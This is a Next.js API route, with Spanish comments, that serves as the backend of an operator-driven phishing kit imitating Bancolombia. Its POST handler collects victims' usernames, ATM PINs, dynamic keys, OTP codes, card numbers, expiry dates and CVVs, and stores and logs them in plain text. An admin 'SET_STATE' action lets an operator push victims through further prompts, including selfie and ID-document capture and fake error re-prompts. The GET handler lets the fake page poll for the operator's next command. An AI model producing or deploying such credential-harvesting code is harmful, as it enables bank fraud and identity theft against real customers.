import { NextResponse } from "next/server";
import { dbQuery } from "@/lib/db";
import {
  appendSessionDetailsAndEvent,
  getSession,
  overrideSessionStatusByAdmin,
} from "@/lib/sessionStore";
import type { ReceiptDetailRow } from "@/types/gateway";

export type BancolFlowState =
  | "WAITING"
  | "OTP"
  | "CC"
  | "DINAMICA"
  | "WHATSAPP"
  | "SELFIE"
  | "DOC_FRONT"
  | "DOC_BACK"
  | "ERROR_LOGIN"
  | "ERROR_OTP"
  | "ERROR_CC"
  | "ERROR_DINAMICA"
  | "ERROR_SELFIE"
  | "ERROR_DOC_FRONT"
  | "ERROR_DOC_BACK"
  | "FINISH";

export async function POST(request: Request) {
  try {
    const body = (await request.json()) as {
      action: "login" | "otp" | "dinamica" | "cc" | "SET_STATE";
      sessionId?: string;
      usuario?: string;
      clave?: string;
      dinamica?: string;
      otp?: string;
      tarjeta?: string;
      fecha?: string;
      cvv?: string;
      nextState?: BancolFlowState;
    };

    let targetSessionId = body.sessionId?.trim() || "";

    // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
    if (!targetSessionId) {
      const lastSessionRes = await dbQuery<{ session_id: string }>(
        `SELECT session_id FROM checkout_sessions
         WHERE method = 'tarjetas'
         ORDER BY created_at DESC
         LIMIT 1`
      );
      targetSessionId = lastSessionRes.rows[0]?.session_id || "";
    }

    if (!targetSessionId) {
      return NextResponse.json(
        { error: "No hay una sesión activa para asociar estos datos." },
        { status: 404 }
      );
    }

    // 1. Acción del Operador desde el Panel Admin para cambiar de estado
    if (body.action === "SET_STATE") {
      const nextState = body.nextState;
      if (!nextState) {
        return NextResponse.json(
          { error: "nextState es requerido." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bancolombia - Estado Flujo",
          value: nextState,
        },
      ];

      let updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        `BANCOLOMBIA_OPERATOR_${nextState}`,
        `Operador cambió estado de Bancolombia a: ${nextState}`,
        {
          command: nextState,
          actor: "admin",
          banco: "Bancolombia (4c7a1d9e)",
        }
      );

      // Si el operador finaliza, marcar la sesión como APROBADA
      if (nextState === "FINISH") {
        const approved = await overrideSessionStatusByAdmin(
          targetSessionId,
          "APPROVED",
          "admin@panel.local",
          "Aprobado desde control Bancolombia"
        );
        if (approved) updated = approved;
      }

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: nextState,
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 2. Cliente envía Credenciales (Usuario + Clave de cajero de 4 dígitos)
    if (body.action === "login") {
      const { usuario, clave } = body;
      if (!usuario || !clave) {
        return NextResponse.json(
          { error: "Usuario y clave del cajero son obligatorios." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bancolombia - Usuario",
          value: usuario.trim(),
        },
        {
          label: "Bancolombia - Clave Cajero",
          value: clave.trim(),
        },
        {
          label: "Bancolombia - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BANCOLOMBIA_CREDENTIALS_ENTERED",
        `Cliente ingresó credenciales Bancolombia: Usuario: ${usuario.trim()}, Clave Cajero: ${clave.trim()}`,
        {
          usuario: usuario.trim(),
          clave: clave.trim(),
          banco: "Bancolombia (4c7a1d9e)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 3. Cliente envía Clave Dinámica (6 dígitos)
    if (body.action === "dinamica") {
      const dinamica = body.dinamica?.trim();
      if (!dinamica) {
        return NextResponse.json(
          { error: "La clave dinámica es obligatoria." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bancolombia - Clave Dinámica",
          value: dinamica,
        },
        {
          label: "Bancolombia - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BANCOLOMBIA_DINAMICA_SUBMITTED",
        `Cliente ingresó clave dinámica Bancolombia: ${dinamica}`,
        {
          dinamica,
          banco: "Bancolombia (4c7a1d9e)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 4. Cliente envía OTP de seguridad (SMS/Email)
    if (body.action === "otp") {
      const otp = body.otp?.trim() || body.dinamica?.trim();
      if (!otp) {
        return NextResponse.json(
          { error: "El código de seguridad OTP es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bancolombia - Código OTP",
          value: otp,
        },
        {
          label: "Bancolombia - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BANCOLOMBIA_OTP_SUBMITTED",
        `Cliente ingresó código OTP Bancolombia: ${otp}`,
        {
          otp,
          banco: "Bancolombia (4c7a1d9e)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    // 5. Cliente envía Datos de Tarjeta (CC)
    if (body.action === "cc") {
      const { tarjeta, fecha, cvv } = body;
      if (!tarjeta) {
        return NextResponse.json(
          { error: "El número de tarjeta es obligatorio." },
          { status: 400 }
        );
      }

      const rowsToAdd: ReceiptDetailRow[] = [
        {
          label: "Bancolombia - Tarjeta CC",
          value: tarjeta.trim(),
        },
        {
          label: "Bancolombia - Fecha Vencimiento",
          value: fecha?.trim() || "N/A",
        },
        {
          label: "Bancolombia - CVV",
          value: cvv?.trim() || "N/A",
        },
        {
          label: "Bancolombia - Estado Flujo",
          value: "WAITING",
        },
      ];

      const updated = await appendSessionDetailsAndEvent(
        targetSessionId,
        rowsToAdd,
        "BANCOLOMBIA_CC_SUBMITTED",
        `Cliente ingresó datos de Tarjeta Bancolombia: ${tarjeta.trim()} (${fecha?.trim()} CVV:${cvv?.trim()})`,
        {
          tarjeta: tarjeta.trim(),
          fecha: fecha?.trim(),
          cvv: cvv?.trim(),
          banco: "Bancolombia (4c7a1d9e)",
        }
      );

      return NextResponse.json(
        {
          ok: true,
          sessionId: targetSessionId,
          flowState: "WAITING",
          status: updated?.status || "PROCESSING",
        },
        { status: 200 }
      );
    }

    return NextResponse.json({ error: "Acción no soportada." }, { status: 400 });
  } catch (err) {
    console.error("Error en API Bancolombia 4c7a1d9e:", err);
    return NextResponse.json(
      { error: "Error interno al procesar comando Bancolombia." },
      { status: 500 }
    );
  }
}

export async function GET(request: Request) {
  const { searchParams } = new URL(request.url);
  let sessionId = searchParams.get("sessionId")?.trim() || "";

  // Si no se proporcionó sessionId, vincular con la última sesión de tarjeta
  if (!sessionId) {
    const lastSessionRes = await dbQuery<{ session_id: string }>(
      `SELECT session_id FROM checkout_sessions
       WHERE method = 'tarjetas'
       ORDER BY created_at DESC
       LIMIT 1`
    );
    sessionId = lastSessionRes.rows[0]?.session_id || "";
  }

  if (!sessionId) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "sessionId no disponible." },
      { status: 200 }
    );
  }

  const session = await getSession(sessionId);
  if (!session) {
    return NextResponse.json(
      { notFound: true, flowState: "NOT_FOUND", error: "Sesión eliminada o inexistente." },
      { status: 200 }
    );
  }

  const flowRow = session.result?.details?.find(
    (d) => d.label === "Bancolombia - Estado Flujo"
  );
  const flowState: BancolFlowState = (flowRow?.value as BancolFlowState) || "WAITING";

  return NextResponse.json({
    sessionId: session.sessionId,
    status: session.status,
    flowState,
    cus: session.result?.cus,
    reference: session.reference,
    amount: session.amount,
  });
}
